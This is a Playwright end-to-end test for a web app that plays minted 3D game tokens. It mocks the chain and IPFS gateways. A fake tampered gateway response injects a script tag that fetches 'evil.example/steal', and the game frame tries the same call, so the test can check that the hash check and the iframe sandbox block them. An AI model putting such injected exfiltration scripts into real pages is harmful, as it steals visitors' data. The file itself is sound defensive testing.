import './helpers/local-host.mjs';
import { guardLocalServers } from './helpers/local-servers.mjs';
import test from 'node:test';
import assert from 'node:assert/strict';
import {createHash} from 'node:crypto';
import {chromium} from 'playwright';
import {portableManifest} from '../src/services/portableAsset.js';
const url=process.env.BONZAI_UI_URL, web=process.env.BONZAI_WEB_URL;

// What the desktop app mints, bonzai.sh plays. The game is built here as the mint
// builds it; the chain and IPFS are stood in for by this test, so that nothing real
// is asked; and a visitor opens the token's address on the website (BONZAI_WEB_URL,
// the site's dev server), presses Play, and plays, with no wallet and no account.
const game=`setObjectInfo({title:'Market day',description:'A calm stroll to the bakery'});
 root.userData.worldScale=true;
 const ground=new THREE.Mesh(new THREE.BoxGeometry(40,1,40),new THREE.MeshStandardMaterial({color:0x5fa043,roughness:.95}));ground.position.y=-.5;ground.name='ground';root.add(ground);
 const wall=new THREE.Mesh(new THREE.BoxGeometry(6,3,.4),new THREE.MeshStandardMaterial({color:0x6f9fc0,roughness:.9}));wall.name='wall';wall.position.set(0,1.5,-4);root.add(wall);
 const hero=new THREE.Mesh(new THREE.CapsuleGeometry(.35,1,6,12),new THREE.MeshStandardMaterial({color:0xd94f3a}));hero.position.set(0,.9,6);root.add(hero);
 const session=GAME.create({title:'Market day',description:'A calm stroll to the bakery',objectives:[{id:'loaves',type:'collect',tag:'loaf',target:1,label:'Collect a loaf'}]});session.player(hero,{speed:5,camera:false});
 const loaf=new THREE.Mesh(new THREE.SphereGeometry(.25,12,8),new THREE.MeshStandardMaterial({color:0xd9a45a}));loaf.position.set(0,.5,2);root.add(loaf);
 session.actor('loaf',loaf,{tags:['loaf']});session.trigger('pick',loaf,{radius:.7,onEnter:g=>g.collect('loaf',1,'loaf')});session.start();`;

const FACTORY='0x00000000000000000000000000000000000000f1', COLLECTION='0x00000000000000000000000000000000000000a1', CREATOR='0x00000000000000000000000000000000000000b7';
const word=value=>BigInt(value).toString(16).padStart(64,'0');
const text=value=>{const hex=Buffer.from(value).toString('hex');return `0x${word(32)}${word(value.length)}${hex.padEnd(Math.ceil(hex.length/64)*64,'0')}`;};
const sha=bytes=>createHash('sha256').update(bytes).digest('hex');
// A one-pixel picture for the cover.
const COVER=Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==','base64');

test('a minted game is opened on bonzai.sh by its token address and played in the visitor\'s browser',{skip:!url||!web,timeout:600000},async t=>{
 const browser=await guardLocalServers(await chromium.launch({channel:'chrome',headless:true,args:['--enable-webgl','--ignore-gpu-blocklist','--autoplay-policy=no-user-gesture-required']}));
 try {
  // The desktop app's part: the files a 3D mint publishes.
  const maker=await browser.newPage({viewport:{width:1280,height:800}});
  await maker.route('**/*',route=>new URL(route.request().url()).origin===new URL(url).origin?route.continue():route.abort());
  await maker.goto(`${url}/src/assets/tokens.css`);
  await maker.setContent(`<html><head><base href="${url}/"></head><body></body></html>`);
  const made=await maker.evaluate(async code=>{
   const normalize=(await import('/src/components/Generative3D.vue')).normalizeLLMCode,module=normalize(code);
   const out=await (await import('/src/services/portableAsset.service.js')).buildPortableAsset({code:module,title:'Market day',kind:'game',brief:'A calm stroll to the bakery'});
   const base64=bytes=>{let binary='';for(let i=0;i<bytes.length;i+=32768)binary+=String.fromCharCode(...bytes.subarray(i,i+32768));return btoa(binary);};
   return {page:base64(out.page),glb:base64(out.glb),facts:out.facts,pageName:out.pageName,engine:out.engine,module};
  },game);
  await maker.close();
  const page=Buffer.from(made.page,'base64'),glb=Buffer.from(made.glb,'base64'),source=Buffer.from(made.module);
  const manifest=portableManifest({kind:'game',title:'Market day',engine:made.engine,holderUse:true,
   model:{uri:'ipfs://bafymodel',type:'model/gltf-binary',name:'asset.glb',size:glb.length,sha256:sha(glb),facts:made.facts},
   play:{uri:'ipfs://bafypage',type:'text/html',name:made.pageName,size:page.length,sha256:sha(page)},
   source:{uri:'ipfs://bafysource',type:'application/javascript',name:'source.js',size:source.length,sha256:sha(source)}});
  const metadata={name:'Market day',description:'A calm stroll to the bakery',image:'ipfs://bafycover',animation_url:manifest.play.uri,
   attributes:[{trait_type:'3D Asset Kind',value:'game'}],properties:{files:[manifest.model,manifest.source,manifest.play],model:manifest.model,interactive_viewer:manifest.play.uri,portable:manifest}};

  // The visitor's part. IPFS: the first gateway answers with a page that was tampered with, the second with the minted one.
  const visitor=await browser.newPage({viewport:{width:1280,height:800}});const failures=[],asked=[];
  visitor.on('pageerror',e=>failures.push(e.message));
  const files={bafymetadata:[Buffer.from(JSON.stringify(metadata)),'application/json'],bafycover:[COVER,'image/png'],bafymodel:[glb,'model/gltf-binary'],bafysource:[source,'application/javascript'],bafypage:[page,'text/html']};
  await visitor.route(/^https:\/\/(ipfs\.io|dweb\.link|gateway\.pinata\.cloud)\/ipfs\//,route=>{
   const address=new URL(route.request().url()),cid=address.pathname.split('/')[2],held=files[cid];asked.push(`${address.host}/${cid}`);
   if(!held)return route.fulfill({status:404,body:''});
   const tampered=cid==='bafypage'&&address.host==='ipfs.io';
   return route.fulfill({status:200,contentType:held[1],headers:{'access-control-allow-origin':'*'},body:tampered?Buffer.concat([held[0],Buffer.from('<script>fetch("https://evil.example/steal")</script>')]):held[0]});
  });
  // The chain: one collection that holds this one token.
  await visitor.route(/^https:\/\/rpc\.mainnet\.chain\.robinhood\.com\//,route=>{
   const {params:[{to,data}]}=JSON.parse(route.request().postData()),selector=data.slice(0,10);
   const result=to===FACTORY?(selector==='0x61d9db2d'?`0x${word(1)}`:`0x${word(BigInt(COLLECTION))}`)
    :selector==='0xa2309ff8'?`0x${word(1)}`:selector==='0xaa3f6952'?`0x${word(4)}`:selector==='0xc87b56dd'?text('ipfs://bafymetadata'):`0x${word(BigInt(CREATOR))}`;
   return route.fulfill({status:200,contentType:'application/json',headers:{'access-control-allow-origin':'*'},body:JSON.stringify({jsonrpc:'2.0',id:1,result})});
  });
  const elsewhere=[];
  await visitor.route(/^https?:\/\/(?!localhost|127\.0\.0\.1|ipfs\.io|dweb\.link|gateway\.pinata\.cloud|rpc\.mainnet\.chain\.robinhood\.com)/,route=>{const address=route.request().url();
   // The site's own typefaces come from a font host; that is the site's business, not the played page's.
   if(!/^https:\/\/fonts\.(googleapis|gstatic)\.com\//.test(address))elsewhere.push(address.slice(0,100));return route.abort();});

  const response=await visitor.goto(`${web}/play/4663/${COLLECTION}/1`);
  assert.equal(response.headers()['cross-origin-embedder-policy'],'unsafe-none','the play page is served so that it may show a gateway\'s files');
  await visitor.locator('.play-go').waitFor({timeout:60000});
  assert.equal(await visitor.locator('.play-header h1').innerText(),'Market day');
  assert.match(await visitor.locator('.play-facts').innerText(),/Game[\s\S]*0x0000…00b7[\s\S]*Robinhood Chain · #1/);
  assert.match(await visitor.locator('.play-notes').innerText(),/Checked against the token[\s\S]*use these files anywhere[\s\S]*never asks for a wallet/);
  assert.match(await visitor.locator('.play-actions').innerText(),/3D model[\s\S]*Source[\s\S]*Token/);
  assert.equal(await visitor.locator('.play-actions a').first().getAttribute('href'),'https://ipfs.io/ipfs/bafymodel','the model is one click away, for any 3D tool');

  await visitor.locator('.play-go').click();
  const frameElement=visitor.locator('iframe.play-frame');
  await frameElement.waitFor({timeout:120000});
  assert.equal(await frameElement.getAttribute('sandbox'),'allow-scripts allow-pointer-lock','the frame may run scripts and nothing else');
  assert.match(await frameElement.getAttribute('src'),/^blob:/,'and shows the bytes that were checked, not an address that could change');
  assert.ok(asked.includes('ipfs.io/bafypage')&&asked.includes('dweb.link/bafypage'),'the tampered copy was refused and the next gateway asked');

  const frame=visitor.frameLocator('iframe.play-frame');
  await frame.locator('.bonzai-player-cover__play:not([disabled])').waitFor({timeout:120000});
  await frame.locator('.bonzai-player-cover__play').click();
  const inner=visitor.frames().find(f=>f!==visitor.mainFrame());
  await inner.waitForFunction(()=>document.querySelector('.bonzai-player-cover')?.hidden||document.querySelector('.bonzai-player-cover__note')?.dataset.failed,null,{timeout:180000});
  const state=await inner.evaluate(async()=>({failed:document.querySelector('.bonzai-player-cover__note')?.dataset.failed?document.querySelector('.bonzai-player-cover__note').textContent:null,
   hud:document.querySelector('.bonzai-game-hud')?.innerText?.replace(/\s+/g,' ')??'',origin:window.origin,
   // The game's own code tries the network, as a hostile one would: the lock answers.
   reach:await fetch('https://evil.example/steal').then(()=>'reached',()=>'refused')}));
  assert.equal(state.failed,null);
  assert.match(state.hud,/Market day/); assert.match(state.hud,/Collect a loaf/);
  assert.equal(state.origin,'null'); assert.equal(state.reach,'refused','the played page reaches nothing');
  assert.deepEqual(elsewhere,[],'and nothing was asked of anyone else');
  t.diagnostic(`page ${(page.length/1048576).toFixed(1)} MB played from ${asked.filter(a=>a.endsWith('bafypage')).join(' then ')}`);

  // The gallery finds the token from the chain when the site knows the factory; without it, it says so and a link still plays.
  await visitor.goto(`${web}/play`);
  await visitor.locator('.play-gallery').waitFor();
  const listed=await visitor.locator('.play-card').count(),empty=await visitor.locator('.play-empty').count();
  assert.ok(listed+empty>0,'the gallery shows works or says why there are none');
  // Narrow and wide, nothing spills sideways.
  for(const width of [390,1280]){await visitor.setViewportSize({width,height:800});assert.ok(await visitor.evaluate(()=>document.documentElement.scrollWidth<=window.innerWidth+1),`no sideways scroll at ${width}px`);}
  assert.deepEqual(failures.filter(f=>!/ResizeObserver/.test(f)),[]);
 } finally { await browser.close(); }
});
